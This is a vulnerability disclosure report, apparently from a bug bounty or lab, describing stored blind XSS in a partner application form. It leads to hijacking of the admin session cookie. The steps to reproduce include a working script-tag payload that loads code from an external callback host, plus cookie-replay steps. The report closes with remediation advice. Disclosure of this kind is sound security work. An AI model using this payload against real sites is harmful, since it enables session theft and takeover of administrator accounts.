## Title
Blind XSS - PartnerHub

## Description
**Affected URL:** https://partnerhub.pwnedbox.site/

**Affected Parameter / Field:** `Country / region`, `Primary region(s)`, `Relevant experience`, and `What would you like to achieve together?` (Partner Application Form)  

**Vulnerability Type:** Blind Cross-Site Scripting (Blind XSS) -> Admin Account Takeover

A **Blind Cross-Site Scripting (XSS)** vulnerability exists across multiple input fields (**Country / region**, **Primary region(s)**, **Relevant experience**, and **What would you like to achieve together?**) of the public partnership application form (`https://partnerhub[.]pwnedbox.site/apply.php`). User-supplied input submitted in the partner application is stored in the backend database and rendered unescaped inside the administrative application review page (`/admin/view.php?id=<ID>`).

Because the `PHPSESSID` session cookie lacks the `HttpOnly` flag and the application fails to sanitize HTML tags or enforce a Content Security Policy, an unauthenticated attacker can inject an external script payload (`<sCRipT src=...>`) that executes automatically when an administrator reviews the application—exfiltrating the administrator's session cookie and enabling **full administrative account takeover**.

## Steps to Reproduce
1. Navigate to `https://partnerhub[.]pwnedbox.site/apply.php`, fill in valid details for the remaining required fields, enter `'"><sCRipT src="https://xss[.]report/c/{account_name}"></sCRipT>` into **Country / region**, **Primary region(s)**, **Relevant experience**, and **What would you like to achieve together?**, and submit the application.
2. Log in to the admin portal (`https://partnerhub[.]pwnedbox.site/admin/login.php`) and open the submitted application (`/admin/view.php?id=1`).
3. Observe on `xss[.]report` that the Blind XSS callback fires immediately, capturing the admin URL, screenshot, and non-`HttpOnly` `PHPSESSID` cookie (`de9d6165bafd20a10de459c5fb337ded`).
4. In an unauthenticated browser session, replace the `PHPSESSID` cookie value via DevTools (`Application -> Cookies`) with the captured admin `PHPSESSID` and navigate to `https://partnerhub[.]pwnedbox.site/admin/index.php` to confirm full administrative access.

## POC (Proof of Concept)
**1. Submit partner application form with payload in input fields on https://partnerhub.pwnedbox.site/**

<img width="1599" height="817" alt="image" src="https://github.com/user-attachments/assets/acce5886-e490-428f-856d-2c6ce7e39dee" />


**2. Log in as admin and view the submitted application**

<img width="1599" height="808" alt="image" src="https://github.com/user-attachments/assets/fb05622d-9a7b-4093-8619-96ffd6e3cbe7" />


**3. See that admin's cookie has been captured via xss.report**

<img width="1599" height="818" alt="image" src="https://github.com/user-attachments/assets/0357ad50-60f8-451e-8e1a-5396692479d8" />


**4. Use cookie of admin in normal user's browser session**

<img width="1600" height="793" alt="image" src="https://github.com/user-attachments/assets/bc5ec2d9-1a43-442b-8ab2-18bf8eeac57d" />


**5. Observe admin account takeover**

<img width="1600" height="751" alt="image" src="https://github.com/user-attachments/assets/8b64cdc6-7e0f-4ab9-904f-509cfca85d47" />


## Impact
An unauthenticated external attacker can achieve **full administrative account takeover** without needing prior credentials or user interaction beyond normal administrative workflow (reviewing incoming partner applications). Successful exploitation allows an attacker to:
* Steal active administrator session cookies (`PHPSESSID`) and hijack privileged Partner Operations sessions.
* View, modify, approve, or decline all confidential partnership applications and applicant records.
* Deface the website or pivot to further server-side attacks from the authenticated admin panel.

## Remediation
* **Context-Aware Output Encoding:** Encode all user-supplied partner application fields (`Country / region`, `Primary region(s)`, `Relevant experience`, `What would you like to achieve together?`, etc.) using HTML entity encoding (`<` to `&lt;`, `>` to `&gt;`, `"` to `&quot;`, `'` to `&#x27;`) before rendering them inside `/admin/view.php` and `/admin/index.php`.
* **Set `HttpOnly` and `Secure` Cookie Flags:** Configure the `PHPSESSID` session cookie with `HttpOnly`, `Secure`, and `SameSite=Strict` (or `Lax`) attributes so sensitive session tokens cannot be read via `document.cookie`.
* **Implement Content Security Policy (CSP):** Configure a strict `Content-Security-Policy` HTTP response header (e.g., `default-src 'self'; script-src 'self'`) to block unauthorized external script domains and inline JavaScript execution.
